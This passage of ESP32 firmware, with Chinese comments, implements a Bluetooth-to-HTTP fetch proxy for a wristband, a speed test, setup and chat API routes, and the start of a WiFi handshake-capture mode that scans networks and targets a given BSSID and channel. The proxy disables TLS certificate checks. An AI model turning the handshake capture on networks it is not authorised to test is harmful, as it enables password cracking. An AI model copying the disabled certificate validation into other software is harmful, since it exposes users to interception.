      if (c == '\\') { ++i; continue; }
      if (c == '"') inStr = false;
    } else {
      if (c == '"') inStr = true;
      else if (c == '{') ++depth;
      else if (c == '}') {
        --depth;
        if (depth == 0) {
          String msg = gP4SppRxBuffer.substring(braceStart, i + 1);
          gP4SppRxBuffer = gP4SppRxBuffer.substring(i + 1);
          return msg;
        }
      }
    }
  }
  return "";  // 不完整
}

// 处理 FetchBridge 握手消息
static void p4HandleHandshake(JsonDocument& doc) {
  int count = doc["count"] | 0;
  String pkg = doc["pkg"] | "";
  if (!pkg.isEmpty()) gP4PeerPackage = pkg;

  Serial.printf("P4_HS count=%d pkg=%s\n", count, pkg.c_str());

  // 和 AstroBox 插件一样：count > 0 标记会话为已打开
  if (count > 0) {
    gP4HsDone = true;
    gP4HsCount = count;
    Serial.println("P4_HS_DONE");
  }

  // 和 AstroBox 插件一样：count < 2 时回送 count+1 + caps
  if (count < 2) {
    JsonDocument resp;
    resp["tag"] = "__hs__";
    resp["count"] = count + 1;
    JsonObject caps = resp["caps"].to<JsonObject>();
    // ESP32 能力声明：v1 基线（base64 + 无压缩 + 无分块）
    // 和 AstroBox 插件的 local_caps_value() 格式完全一致
    caps["version"] = 1;
    caps["chunk"] = false;
    caps["maxChunkSize"] = 0;
    caps["stream"] = false;
    caps["ack"] = false;
    caps["ackWindow"] = 0;
    JsonArray encs = caps["encodings"].to<JsonArray>();
    encs.add("base64");
    encs.add("text");
    JsonArray comps = caps["compressions"].to<JsonArray>();
    comps.add("none");
    String out;
    serializeJson(resp, out);
    p4SendJson(out);
  }
}

// 处理 fetch 请求 — 代发 HTTP 请求并将响应回传手环
static void p4HandleFetch(JsonDocument& doc) {
  // FetchBridge 协议: {tag:"fetch", id, url, options:{method,headers,body,...}}
  String url = doc["url"] | "";
  // id 可以是 string 或 int，统一转为 string
  String fetchId;
  if (doc["id"].is<const char*>()) {
    fetchId = doc["id"].as<String>();
  } else {
    fetchId = String(doc["id"] | 0);
  }

  // 从 options 子对象读取请求参数
  String method = "GET";
  String reqBody = "";
  if (doc["options"].is<JsonObject>()) {
    JsonObject opts = doc["options"].as<JsonObject>();
    if (opts["method"].is<const char*>()) method = opts["method"].as<String>();
    if (opts["body"].is<const char*>()) reqBody = opts["body"].as<String>();
  }
  method.toUpperCase();

  gP4LastFetchUrl = url;
  gP4FetchCount++;
  Serial.printf("P4_FETCH id=%s method=%s url=%s\n", fetchId.c_str(), method.c_str(), url.c_str());

  if (url.isEmpty()) {
    gP4FetchErrors++;
    JsonDocument err;
    err["tag"] = "fetch";
    err["id"] = fetchId;
    JsonObject er = err["resp"].to<JsonObject>();
    er["ok"] = false;
    er["status"] = 0;
    er["statusText"] = "missing url";
    er["body"] = "";
    er["raw"] = false;
    String out;
    serializeJson(err, out);
    p4SendJson(out);
    return;
  }

  HTTPClient http;
  http.setReuse(false);
  http.setTimeout(15000);

  bool useHttps = url.startsWith("https://");
  WiFiClientSecure secureClient;
  WiFiClient plainClient;

  bool ok;
  if (useHttps) {
    secureClient.setInsecure();  // 不校验证书（手环场景无法管理 CA）
    ok = http.begin(secureClient, url);
  } else {
    ok = http.begin(plainClient, url);
  }

  if (!ok) {
    gP4FetchErrors++;
    JsonDocument err;
    err["tag"] = "fetch";
    err["id"] = fetchId;
    JsonObject er = err["resp"].to<JsonObject>();
    er["ok"] = false;
    er["status"] = 0;
    er["statusText"] = "http_begin_failed";
    er["body"] = "";
    er["raw"] = false;
    String out;
    serializeJson(err, out);
    p4SendJson(out);
    return;
  }

  // 设置请求头（从 options.headers 读取）
  if (doc["options"].is<JsonObject>() &&
      doc["options"]["headers"].is<JsonObject>()) {
    JsonObject hdrs = doc["options"]["headers"].as<JsonObject>();
    for (JsonPair kv : hdrs) {
      http.addHeader(kv.key().c_str(), kv.value().as<String>());
    }
  }

  int httpCode;
  if (method == "GET") {
    httpCode = http.GET();
  } else if (method == "POST") {
    httpCode = http.POST(reqBody);
  } else if (method == "PUT") {
    httpCode = http.PUT(reqBody);
  } else if (method == "DELETE") {
    httpCode = http.sendRequest("DELETE");
  } else if (method == "HEAD") {
    httpCode = http.sendRequest("HEAD");
  } else {
    httpCode = http.sendRequest(method.c_str());
  }

  gP4LastFetchStatus = httpCode;

  if (httpCode <= 0) {
    gP4FetchErrors++;
    JsonDocument err;
    err["tag"] = "fetch";
    err["id"] = fetchId;
    JsonObject er = err["resp"].to<JsonObject>();
    er["ok"] = false;
    er["status"] = 0;
    er["statusText"] = String("http_error: ") + http.errorToString(httpCode);
    er["body"] = "";
    er["raw"] = false;
    String out;
    serializeJson(err, out);
    p4SendJson(out);
    http.end();
    return;
  }

  // 获取响应头 — 按 PROTOCOL.md 格式放入 headers 对象
  String respBody = http.getString();
  http.end();

  // 构建响应消息（遵循 FetchBridge v1 格式）
  JsonDocument resp;
  resp["tag"] = "fetch";
  resp["id"] = fetchId;
  JsonObject r = resp["resp"].to<JsonObject>();
  r["ok"] = (httpCode >= 200 && httpCode < 400);
  r["status"] = httpCode;
  r["statusText"] = http.errorToString(httpCode);

  // 响应头放入 headers 对象
  JsonObject respHdrs = r["headers"].to<JsonObject>();
  for (int i = 0; i < http.headers(); ++i) {
    String hName = http.headerName(i);
    String hVal = http.header(i);
    if (!hName.isEmpty()) {
      hName.toLowerCase();  // 规范化：小写
      respHdrs[hName] = hVal;
    }
  }

  // 检查响应体是否为可打印文本
  bool isText = true;
  for (size_t i = 0; i < respBody.length() && i < 512; ++i) {
    char c = respBody[i];
    if ((c < 0x20 && c != '\n' && c != '\r' && c != '\t') || c == 0x7f) {
      isText = false;
      break;
    }
  }

  if (isText && respBody.length() <= 4096) {
    r["body"] = respBody;
    r["raw"] = false;
    r["bodyEncoding"] = "text";
  } else {
    // base64 编码（v1/v2 基线，任何端都必须支持）
    size_t b64Len = 0;
    mbedtls_base64_encode(nullptr, 0, &b64Len,
                          (const unsigned char*)respBody.c_str(), respBody.length());
    if (b64Len > 0 && b64Len < 8192) {
      char* b64Buf = (char*)malloc(b64Len + 1);
      if (b64Buf) {
        size_t written = 0;
        mbedtls_base64_encode((unsigned char*)b64Buf, b64Len, &written,
                              (const unsigned char*)respBody.c_str(), respBody.length());
        b64Buf[written] = '\0';
        r["body"] = String(b64Buf);
        r["raw"] = true;
        r["bodyEncoding"] = "base64";
        free(b64Buf);
      } else {
        r["body"] = "response_too_large";
        r["raw"] = false;
        r["bodyEncoding"] = "text";
      }
    } else {
      r["body"] = "response_too_large";
      r["raw"] = false;
      r["bodyEncoding"] = "text";
    }
  }

  String out;
  serializeJson(resp, out);
  p4SendJson(out);
  Serial.printf("P4_FETCH_RESP id=%s status=%d bodyLen=%d\n",
                fetchId.c_str(), httpCode, (int)respBody.length());
}

// 处理 SPP 缓冲区中的 JSON 消息
static void p4ProcessSppMessages() {
  // 和 AstroBox 插件一样：始终处理 SPP 消息（握手 + fetch + ack）
  // 不依赖 proxy 状态 — 握手在 proxy 启动之前就需要处理
  if (!gP4SppConnected) return;

  while (gP4SppRxBuffer.length() > 0) {
    String msg = p4ExtractJsonMessage();
    if (msg.isEmpty()) break;

    Serial.printf("P4_RX: %s\n", msg.c_str());

    JsonDocument doc;
    if (deserializeJson(doc, msg)) {
      Serial.println("P4_JSON_PARSE_ERROR");
      gP4FetchErrors++;
      continue;
    }

    String tag = doc["tag"] | "";
    if (tag == "__hs__") {
      p4HandleHandshake(doc);
    } else if (tag == "fetch") {
      // 提取 id（支持 string 或 int）
      String fetchId;
      if (doc["id"].is<const char*>()) fetchId = doc["id"].as<String>();
      else fetchId = String(doc["id"] | 0);

      if (!gP4HsDone) {
        // 未完成握手，拒绝请求
        JsonDocument err;
        err["tag"] = "fetch";
        err["id"] = fetchId;
        JsonObject er = err["resp"].to<JsonObject>();
        er["ok"] = false;
        er["status"] = 0;
        er["statusText"] = "handshake_not_complete";
        er["body"] = "";
        er["raw"] = false;
        String out;
        serializeJson(err, out);
        p4SendJson(out);
        continue;
      }
      // 检查包名授权
      if (!gP4ActivePackage.isEmpty() && !gP4PeerPackage.isEmpty() &&
          gP4PeerPackage != gP4ActivePackage) {
        JsonDocument err;
        err["tag"] = "fetch";
        err["id"] = fetchId;
        JsonObject er = err["resp"].to<JsonObject>();
        er["ok"] = false;
        er["status"] = 0;
        er["statusText"] = "package_not_authorized";
        er["body"] = "";
        er["raw"] = false;
        String out;
        serializeJson(err, out);
        p4SendJson(out);
        Serial.printf("P4_PKG_REJECT peer=%s expected=%s\n",
                      gP4PeerPackage.c_str(), gP4ActivePackage.c_str());
        continue;
      }
      p4HandleFetch(doc);
    } else if (tag == "fetch-ack") {
      // v3 ACK 流控帧 — ESP32 v1 不使用分块，忽略
      Serial.println("P4_FETCH_ACK (ignored, v1 no chunking)");
    } else if (tag == "fetch-stream-ack") {
      // v4 流 ACK — ESP32 v1 不使用流，忽略
      Serial.println("P4_FETCH_STREAM_ACK (ignored, v1 no streaming)");
    } else if (tag == "fetch-stream-cancel") {
      // v4 取消流
      Serial.println("P4_FETCH_STREAM_CANCEL (ignored)");
    } else {
      Serial.printf("P4_UNKNOWN_TAG: %s\n", tag.c_str());
    }
  }
}

// 项目4 启动代理
static void p4StartProxy() {
  if (gP4ProxyRunning) return;
  gP4ProxyRunning = true;
  gP4HsDone = false;
  gP4HsCount = 0;
  gP4PeerPackage = "";
  gP4SppRxBuffer = "";
  gP4FetchCount = 0;
  gP4FetchErrors = 0;
  gP4LastActivityMs = millis();
  Serial.printf("P4_PROXY_START pkg=%s\n", gP4ActivePackage.c_str());
}

// 项目4 停止代理
static void p4StopProxy() {
  gP4ProxyRunning = false;
  gP4HsDone = false;
  gP4HsCount = 0;
  gP4PeerPackage = "";
  gP4SppRxBuffer = "";
  Serial.println("P4_PROXY_STOP");
}

// 项目4 主循环
void p4Loop() {
  if (gServerStarted) server.handleClient();

  // 检查 WiFi 连接状态（事件驱动 + 超时兜底）
  // 和项目一一样：依赖 WiFi.setAutoReconnect(true) 自动重连
  if (gP4WifiConnecting) {
    // WiFi 事件处理器 (p4WifiEventHandler) 已经处理了 GOT_IP
    // 这里只做超时兜底：如果 30 秒还没连上，判定失败
    if (gP4WifiConnectStartMs > 0 && millis() - gP4WifiConnectStartMs > 30000) {
      gP4WifiConnected = false;
      gP4WifiConnecting = false;
      wl_status_t wlStatus = WiFi.status();
      if (wlStatus == WL_NO_SSID_AVAIL) gP4WifiError = "ssid_not_found";
      else if (wlStatus == WL_CONNECT_FAILED) gP4WifiError = "connect_failed";
      else gP4WifiError = "timeout";
      gP4WifiConnectStartMs = 0;
      Serial.printf("P4_WIFI_TIMEOUT status=%d error=%s\n", (int)wlStatus, gP4WifiError.c_str());
    }
  }

  // BT 自动重连（重启后或断线后）
  static unsigned long p4BtReconnectStart = 0;
  if (gP4BtConnecting && !gP4SppConnected && !gP4BtScanRunning) {
    if (p4BtReconnectStart == 0) {
      p4BtReconnectStart = millis();
    }
    // 等 3 秒让 WiFi 稳定后再连 BT
    if (millis() - p4BtReconnectStart > 3000) {
      Serial.printf("P4_BT_AUTO_CONNECT_START attempt=%d addr=%s\n", gP4BtReconnectAttempts, gP4BtAddr.c_str());
      bool connected = p4ConnectSpp(gP4BtAddr);
      if (connected) {
        gP4BtConnected = true;
        gP4BtConnecting = false;
        gP4BtReconnectAttempts = 0;
        Serial.println("P4_BT_AUTO_CONNECT_OK");
      } else {
        gP4BtReconnectAttempts++;
        if (gP4BtReconnectAttempts >= 3) {
          gP4BtConnected = false;
          gP4BtConnecting = false;
          Serial.println("P4_BT_AUTO_CONNECT_FAILED after 3 attempts");
        } else {
          // 重置计时器，5秒后重试
          p4BtReconnectStart = millis() - 3000 + 5000;
          Serial.printf("P4_BT_AUTO_CONNECT_RETRY in 5s (attempt %d/3)\n", gP4BtReconnectAttempts);
        }
      }
      p4BtReconnectStart = 0;
    }
  } else {
    p4BtReconnectStart = 0;
  }

  // 处理 SPP 消息
  p4ProcessSppMessages();

  // 心跳 LED
  serviceHeartbeatLed();

  // BOOT 长按切回项目1
  if (digitalRead(kSetupTriggerPin) == LOW) {
    unsigned long btnStart = millis();
    while (digitalRead(kSetupTriggerPin) == LOW) delay(10);
    unsigned long pressDur = millis() - btnStart;
    if (pressDur >= kSetupTriggerHoldMs) {
      Serial.println("P4_BOOT_LONG_PRESS switch to project1");
      prefs.putInt("project", 1);
      gRestartRequested = true;
      return;
    }
  }

  if (gRestartRequested) {
    delay(300);
    ESP.restart();
  }
  delay(2);
}

// ====== 测速后台任务 ======
static void speedTestTask(void* param) {
  bool isDownload = (bool)(intptr_t)param;
  gSpeedTestDownloadMode = isDownload;
  gSpeedTestTotalBytes = 0;
  gSpeedTestStartMs = millis();
  gSpeedTestCurrentKbps = 0;
  gSpeedTestMaxKbps = 0;
  gSpeedTestCompleted = false;
  gSpeedTestStopped = false;
  gSpeedTestRunning = true;
  gSpeedTestLastUpdateMs = millis();
  gSpeedTestLastIntervalBytes = 0;
  gSpeedTestStop = false;

  String host = gSpeedTestHost;
  // 自动添加www前缀（避免baidu.com重定向到https导致只有57字节）
  String urlHost = host;
  if (urlHost.indexOf("www.") != 0 && urlHost.indexOf(".") > 0) {
    urlHost = "www." + host;
  }

  if (isDownload) {
    // ====== 下行测速：循环HTTP GET直到时间到 ======
    WiFiClient client;
    HTTPClient http;
    http.setTimeout(10000);
    http.setFollowRedirects(HTTPC_STRICT_FOLLOW_REDIRECTS);
    http.setConnectTimeout(5000);

    while (gSpeedTestRunning && !gSpeedTestStop &&
           (gSpeedTestDurationMs == 0xFFFFFFFF || millis() - gSpeedTestStartMs < gSpeedTestDurationMs)) {

      String url = String("http://") + urlHost + "/";
      bool ok = http.begin(client, url);
      if (!ok) { delay(500); continue; }

      int httpCode = http.GET();
      if (httpCode <= 0) { http.end(); delay(500); continue; }

      // 读取数据流
      uint8_t buf[2048];
      while (gSpeedTestRunning && !gSpeedTestStop &&
             (gSpeedTestDurationMs == 0xFFFFFFFF || millis() - gSpeedTestStartMs < gSpeedTestDurationMs)) {
        WiFiClient* stream = http.getStreamPtr();
        if (!stream) break;
        size_t avail = stream->available();
        if (avail == 0) {
          // 如果3秒后仍然没有数据且总量为0，放弃这个连接
          if (millis() - gSpeedTestStartMs > 3000 && gSpeedTestTotalBytes == 0) break;
          // 如果已经读取了一些数据但流结束了，跳出内循环重新连接
          if (gSpeedTestTotalBytes > 0) break;
          delay(10);
          continue;
        }
        int rd = stream->readBytes(buf, avail > sizeof(buf) ? sizeof(buf) : avail);
        gSpeedTestTotalBytes += rd;

        // 每200ms更新一次实时速度
        unsigned long now = millis();
        if (now - gSpeedTestLastUpdateMs >= 200) {
          unsigned long intervalBytes = gSpeedTestTotalBytes - gSpeedTestLastIntervalBytes;
          double intervalSec = (now - gSpeedTestLastUpdateMs) / 1000.0;
          if (intervalSec > 0) {
            gSpeedTestCurrentKbps = (double)intervalBytes / intervalSec / 1024.0;
            if (gSpeedTestCurrentKbps > gSpeedTestMaxKbps) gSpeedTestMaxKbps = gSpeedTestCurrentKbps;
          }
          gSpeedTestLastUpdateMs = now;
          gSpeedTestLastIntervalBytes = gSpeedTestTotalBytes;
        }
      }
      http.end();
      // 短暂延迟后重新连接继续下载
      if (gSpeedTestRunning && !gSpeedTestStop) delay(50);
    }
  } else {
    // ====== 上行测速：循环HTTP POST直到时间到 ======
    WiFiClient client;
    HTTPClient http;
    http.setTimeout(10000);
    http.setFollowRedirects(HTTPC_STRICT_FOLLOW_REDIRECTS);
    http.setConnectTimeout(5000);

    size_t uploadSize = 1024 * 50; // 50KB per POST
    uint8_t* uploadBuf = (uint8_t*)malloc(uploadSize);
    if (uploadBuf) {
      memset(uploadBuf, 'A', uploadSize);

      while (gSpeedTestRunning && !gSpeedTestStop &&
             (gSpeedTestDurationMs == 0xFFFFFFFF || millis() - gSpeedTestStartMs < gSpeedTestDurationMs)) {

        String url = String("http://") + urlHost + "/";
        bool ok = http.begin(client, url);
        if (!ok) { delay(500); continue; }

        http.addHeader("Content-Type", "application/octet-stream");
        int code = http.POST(uploadBuf, uploadSize);
        if (code > 0) {
          gSpeedTestTotalBytes += uploadSize;
        }
        http.end();

        // 每200ms更新实时速度
        unsigned long now = millis();
        if (now - gSpeedTestLastUpdateMs >= 200) {
          unsigned long intervalBytes = gSpeedTestTotalBytes - gSpeedTestLastIntervalBytes;
          double intervalSec = (now - gSpeedTestLastUpdateMs) / 1000.0;
          if (intervalSec > 0) {
            gSpeedTestCurrentKbps = (double)intervalBytes / intervalSec / 1024.0;
            if (gSpeedTestCurrentKbps > gSpeedTestMaxKbps) gSpeedTestMaxKbps = gSpeedTestCurrentKbps;
          }
          gSpeedTestLastUpdateMs = now;
          gSpeedTestLastIntervalBytes = gSpeedTestTotalBytes;
        }
      }
      free(uploadBuf);
    }
  }

  // 计算最终平均速度
  unsigned long elapsed = millis() - gSpeedTestStartMs;
  if (elapsed > 0) {
    double avgKbps = (double)gSpeedTestTotalBytes / (elapsed / 1000.0) / 1024.0;
    gSpeedTestCurrentKbps = avgKbps;
  }

  gSpeedTestCompleted = true;
  gSpeedTestRunning = false;
  Serial.printf("P5_SPEEDTEST_DONE mode=%s bytes=%lu kbps=%.1f max=%.1f elapsed=%lu\n",
                isDownload ? "download" : "upload",
                gSpeedTestTotalBytes, gSpeedTestCurrentKbps, gSpeedTestMaxKbps, elapsed);
  vTaskDelete(nullptr);
}

void setupRoutes() {
  const char* keys[] = {"Authorization", "X-Hoshino-Token"};
  server.collectHeaders(keys, 2);
  server.on("/", HTTP_GET, [](){
    if (gOtaMode) {
      server.send_P(200, "text/html; charset=utf-8", kOtaWebUi);
    } else if (gProject5Mode) {
      server.send_P(200, "text/html; charset=utf-8", kProject5WebUi);
    } else if (gProject4Mode) {
      server.send_P(200, "text/html; charset=utf-8", kProject4WebUi);
    } else if (gProject3Mode) {
      server.send_P(200, "text/html; charset=utf-8", kProject3WebUi);
    } else if (gProject2Mode) {
      server.send_P(200, "text/html; charset=utf-8", kProject2WebUi);
    } else {
      server.send_P(200, "text/html; charset=utf-8", kWebUi);
    }
  });
  server.on("/setup/status", HTTP_GET, [](){
    if (server.arg("source") == "watch_quickapp") recordWatchFetchProbe();
    handleStatus(true);
  });
  server.on("/setup/trace", HTTP_GET, [](){ handleFetchTrace(); });
  server.on("/setup/wifi/scan", HTTP_GET, [](){
    if (!requireSetupAp()) return;

    const bool start = server.arg("start") == "1";
    const int state = WiFi.scanComplete();
    JsonDocument response;
    response["ok"] = true;

    if (start) {
      if (state == WIFI_SCAN_RUNNING) {
        response["scanning"] = true;
        sendJson(200, response);
        return;
      }
      if (state >= 0) WiFi.scanDelete();
      // AP+STA keeps the setup page reachable while the radio scans.
      WiFi.mode(WIFI_AP_STA);
      const int started = WiFi.scanNetworks(true, true);
      if (started == WIFI_SCAN_FAILED) {
        jsonError(503, "wifi_scan_failed", "unable to start scan");
        return;
      }
      response["scanning"] = true;
      sendJson(202, response);
      return;
    }

    if (state == WIFI_SCAN_RUNNING) {
      response["scanning"] = true;
      sendJson(200, response);
      return;
    }
    if (state < 0) {
      response["ready"] = false;
      sendJson(200, response);
      return;
    }

    JsonArray networks = response["networks"].to<JsonArray>();
    uint8_t listed = 0;
    for (int i = 0; i < state && listed < kSetupWifiScanMaxResults; ++i) {
      const String name = WiFi.SSID(i);
      if (name.isEmpty()) continue;
      JsonObject network = networks.add<JsonObject>();
      network["ssid"] = name;
      network["rssi"] = WiFi.RSSI(i);
      network["secure"] = WiFi.encryptionType(i) != WIFI_AUTH_OPEN;
      ++listed;
    }
    WiFi.scanDelete();
    response["ready"] = true;
    sendJson(200, response);
  });
  server.on("/setup/bluetooth/scan", HTTP_GET, [](){
    if (!requireSetupAp()) return;
    JsonDocument response;
    response["ok"] = true;

    if (server.arg("start") == "1") {
      if (!gSetupBluetoothScanRunning && !startSetupBluetoothScan()) {
        jsonError(503, "bluetooth_scan_unavailable", "setup scan cannot start");
        return;
      }
      response["scanning"] = true;
      sendJson(202, response);
      return;
    }

    if (gSetupBluetoothScanRunning) {
      response["scanning"] = true;
      sendJson(200, response);
      return;
    }
    if (!gSetupBluetoothScanReady) {
      response["ready"] = false;
      sendJson(200, response);
      return;
    }
    if (gSetupBluetoothScanFailed) {
      jsonError(503, "bluetooth_scan_failed", "Classic Bluetooth discovery failed");
      return;
    }

    JsonArray devices = response["devices"].to<JsonArray>();
    const uint8_t count = gSetupBluetoothResultCount;
    for (uint8_t i = 0; i < count; ++i) {
      const SetupBluetoothDevice& device = gSetupBluetoothResults[i];
      if (device.address[0] == '\0') continue;
      JsonObject item = devices.add<JsonObject>();
      item["name"] = device.name;
      item["address"] = device.address;
      item["rssi"] = device.rssi;
      item["cod"] = device.cod;
    }
    response["ready"] = true;
    sendJson(200, response);
  });
  server.on("/api/v1/status", HTTP_GET, [](){ handleStatus(false); });
  server.on("/api/v1/models", HTTP_GET, [](){
    if (!requireAuth()) return;
    JsonDocument d; d["ok"] = true; JsonArray a=d["models"].to<JsonArray>(); a.add("mimo-v2.5-pro"); a.add("mimo-v2.5"); sendJson(200,d);
  });
  server.on("/setup", HTTP_POST, [](){
    if (!requireSetupAp()) return;
    String b=body(); if (b.isEmpty()) return jsonError(400,"invalid_body","empty or too large");
    JsonDocument d; if (deserializeJson(d,b)) return jsonError(400,"invalid_json","cannot parse json");
    String newSsid=d["ssid"]|""; String newPass=d["wifiPassword"]|"";
    String newMac=d["watchMac"]|""; String newWatchAuth=d["watchAuthKey"]|"";
    String newAp=d["apPassword"]|"hoshino-setup";
    newMac.trim(); newMac.toUpperCase(); newWatchAuth.trim(); newWatchAuth.toLowerCase();
    if (!newMac.isEmpty() && newMac.length()!=17) return jsonError(400,"invalid_watch_mac","expected AA:BB:CC:DD:EE:FF");
    // 不校验AuthKey的内容，只检查长度是否为32（允许非hex字符通过）
    if (!newWatchAuth.isEmpty() && newWatchAuth.length()!=32) return jsonError(400,"invalid_watch_auth","expected 32 characters");
    if (newSsid.length()>64||newPass.length()>128||newAp.length()<8||newAp.length()>63) return jsonError(400,"invalid_config","field length invalid");
    prefs.putString("ssid",newSsid); prefs.putString("wifi_pass",newPass);
    prefs.putString("watch_mac",newMac); prefs.putString("watch_auth",newWatchAuth);
    // 只要配了完整的 Watch MAC + Auth Key，就强制开机自动连接手表，
    // 避免用户配好后重启却因忘勾「自动连接」而无法自动进入工作模式。
    prefs.putBool("watch_auto", newMac.length()==17 && newWatchAuth.length()==32);
    prefs.putString("ap_pass",newAp);
    if (d["autoFactoryReset"].is<bool>()) {
      prefs.putBool("auto_reset", d["autoFactoryReset"].as<bool>());
    }
    prefs.remove("base_url"); prefs.remove("api_key"); prefs.remove("model");
    prefs.remove("asr_model"); prefs.remove("asr_lang"); prefs.remove("native_xiaoai");
    prefs.remove("chat_after_asr"); prefs.remove("local_token"); prefs.remove("ca_pem");
    prefs.remove("max_tokens"); prefs.remove("insecure_tls");
    loadConfig();
    JsonDocument r; r["ok"]=true; r["saved"]=true; r["rebooting"]=true; r["watchConfigured"]=watchMac.length()==17&&watchAuthKey.length()==32; sendJson(200,r);
    // 保存成功后重启，切回正常工作模式（STA 连接已保存的 WiFi）。
    Serial.println("SETUP_SAVED rebooting_to_normal_mode");
    delay(400);   // 让 HTTP 响应发出去
    ESP.restart();
  });
  server.on("/api/v1/config", HTTP_POST, [](){
    if (!requireAuth()) return;
    jsonError(403,"use_setup_ap","Cloud keys, Wi-Fi password and watch auth key can only be changed while connected to the Hoshino-Bridge setup AP.");
  });
  server.on("/api/v1/watch/start", HTTP_POST, [](){
    if (!requireAuth()) return;
    String error;
    if (!startWatchBridge(error)) return jsonError(error=="already_running"?409:400,"watch_start_failed",error);
    JsonDocument out; out["ok"]=true; out["state"]="starting"; sendJson(202,out);
  });
  server.on("/api/v1/watch/stop", HTTP_POST, [](){
    if (!requireAuth()) return;
    stopWatchBridge(); JsonDocument out; out["ok"]=true; out["state"]="stopping"; sendJson(202,out);
  });
  server.on("/api/v1/context/reset", HTTP_POST, [](){
    if (!requireAuth()) return;
    resetWatchConversationContext("api_request");
    JsonDocument out; out["ok"]=true; out["watchConversationTurns"]=0; sendJson(200,out);
  });
  auto chatHandler=[](){
    if (!requireAuth()) return;
    String b=body(); if (b.isEmpty()) return jsonError(400,"invalid_body","empty or too large");
    JsonDocument in; if (deserializeJson(in,b)) return jsonError(400,"invalid_json","cannot parse json");
    String prompt=in["prompt"]|"";
    if (prompt.isEmpty() && in["messages"].is<JsonArray>()) {
      JsonArray arr=in["messages"].as<JsonArray>();
      for (JsonVariant v:arr) if (String(v["role"]|"")=="user") prompt=String((const char*)(v["content"]|""));
    }
    String answer,error; if (!mimoRequest(prompt,answer,error)) return jsonError(502,"mimo_error",error);
    JsonDocument out; out["ok"]=true; out["model"]=model; out["content"]=answer; sendJson(200,out);
  };
  server.on("/api/v1/chat", HTTP_POST, chatHandler);
  server.on("/api/v1/test", HTTP_POST, [](){
    if (!requireAuth()) return;
    String answer,error;
    if (!mimoRequest("Reply with: Hoshino bridge OK",answer,error)) return jsonError(502,"mimo_error",error);
    JsonDocument out; out["ok"]=true; out["model"]=model; out["content"]=answer; sendJson(200,out);
  });
  server.on("/setup/test", HTTP_POST, [](){
    if (!requireSetupAp()) return;
    String b=body(); JsonDocument in; if(!b.isEmpty()) deserializeJson(in,b); String prompt=in["prompt"]|"Reply with Hoshino bridge OK";
    String answer,error; if(!mimoRequest(prompt,answer,error)) return jsonError(502,"mimo_error",error);
    JsonDocument out; out["ok"]=true; out["content"]=answer; sendJson(200,out);
  });
  // 蓝牙连接测试端点（配网模式下可用）
  server.on("/setup/bluetooth/test", HTTP_GET, [](){
    if (!requireSetupAp()) return;
    String macStr = server.arg("mac");
    macStr.trim();
    macStr.toUpperCase();
    uint8_t address[6];
    if (!parseWatchAddress(macStr, address)) {
      jsonError(400, "invalid_mac", "expected AA:BB:CC:DD:EE:FF");
      return;
    }
    if (!beginWatchBluetooth(kBtLocalName)) {
      jsonError(503, "bt_init_failed", "BluetoothSerial init failed");
      return;
    }
    Serial.printf("BT_TEST_START mac=%s\n", macStr.c_str());
    const bool connected = connectWatchWithSdp(address, "bt_test");
    JsonDocument d;
    d["ok"] = connected;
    if (connected) {
      d["channel"] = gWatchResolvedSppChannel;
      d["source"] = gWatchSdpSource;
      Serial.println("BT_TEST_OK");
      watchBt.disconnect();
    } else {
      d["error"] = "connect_failed";
      d["message"] = "Watch did not respond to SPP connection. Check MAC address and ensure watch is in pairing range.";
      Serial.println("BT_TEST_FAILED");
    }
    delay(200);
    watchBt.end();
    sendJson(connected ? 200 : 502, d);
  });

  // 项目切换端点（支持3个项目）
  server.on("/setup/project/switch", HTTP_POST, [](){
    // 支持 ?target=1/2/3 参数，不传则兼容旧行为（项目1<->项目2切换）
    int target = 0;
    if (server.hasArg("target")) {
      target = server.arg("target").toInt();
    }
    if (target == 0) {
      // 兼容旧行为：在项目1和项目2之间切换
      target = gProject2Mode ? 1 : 2;
    }
    if (target < 1 || target > 6) target = 1;
    
    prefs.putInt("project", target);
    // 同步旧标志
    prefs.putBool("project2", target == 2);
    const char* modeNames[] = {"","watch","ble","wifi_capture","mi_band_fetch","speedtest","ota"};
    Serial.printf("PROJECT_SWITCH to=%s rebooting\n", modeNames[target]);
    JsonDocument d;
    d["ok"] = true;
    d["switchingTo"] = String("project") + target;
    sendJson(200, d);
    gRestartRequested = true;
  });

  server.on("/setup/project/status", HTTP_GET, [](){
    JsonDocument d;
    d["ok"] = true;
    d["project"] = gProjectMode;
    d["project2"] = gProject2Mode;
    d["project3"] = gProject3Mode;
    d["project4"] = gProject4Mode;
    d["project5"] = gProject5Mode;
    d["ota"] = gOtaMode;
    sendJson(200, d);
  });

  // ====== 项目3：WiFi握手包抓取路由 ======
  server.on("/p3/scan", HTTP_GET, [](){
    if (!gProject3Mode) { jsonError(403,"not_in_project3",""); return; }
    
    const bool start = server.arg("start") == "1";
    const int state = WiFi.scanComplete();
    JsonDocument response;
    response["ok"] = true;

    if (start) {
      if (state == WIFI_SCAN_RUNNING) {
        response["scanning"] = true;
        sendJson(202, response);
        return;
      }
      if (state >= 0) WiFi.scanDelete();
      // 确保是AP+STA模式
      WiFi.mode(WIFI_AP_STA);
      const int started = WiFi.scanNetworks(true, true);
      if (started == WIFI_SCAN_FAILED) {
        jsonError(503, "wifi_scan_failed", "unable to start scan");
        return;
      }
      response["scanning"] = true;
      sendJson(202, response);
      return;
    }

    if (state == WIFI_SCAN_RUNNING) {
      response["scanning"] = true;
      sendJson(200, response);
      return;
    }
    if (state < 0) {
      response["ready"] = false;
      sendJson(200, response);
      return;
    }

    JsonArray networks = response["networks"].to<JsonArray>();
    for (int i = 0; i < state; i++) {
      JsonObject net = networks.add<JsonObject>();
      net["ssid"] = WiFi.SSID(i);
      net["bssid"] = WiFi.BSSIDstr(i);
      net["rssi"] = WiFi.RSSI(i);
      net["channel"] = WiFi.channel(i);
      net["secure"] = WiFi.encryptionType(i) != WIFI_AUTH_OPEN;
      net["encryption"] = (int)WiFi.encryptionType(i);
    }
    WiFi.scanDelete();
    response["ready"] = true;
    sendJson(200, response);
  });

  server.on("/p3/start", HTTP_GET, [](){
    if (!gProject3Mode) { jsonError(403,"not_in_project3",""); return; }
    if (gCaptureRunning) { jsonError(409,"already_running",""); return; }
    if (!server.hasArg("ssid") || !server.hasArg("bssid") || !server.hasArg("channel")) {
      jsonError(400,"missing_params","ssid, bssid, channel required"); return;
    }
    String ssid = server.arg("ssid");
    String bssidStr = server.arg("bssid");
    int channel = server.arg("channel").toInt();
    String password = server.hasArg("password") ? server.arg("password") : "";
    if (server.hasArg("timeout")) {
      int timeoutVal = server.arg("timeout").toInt();
      if (timeoutVal < 0) {
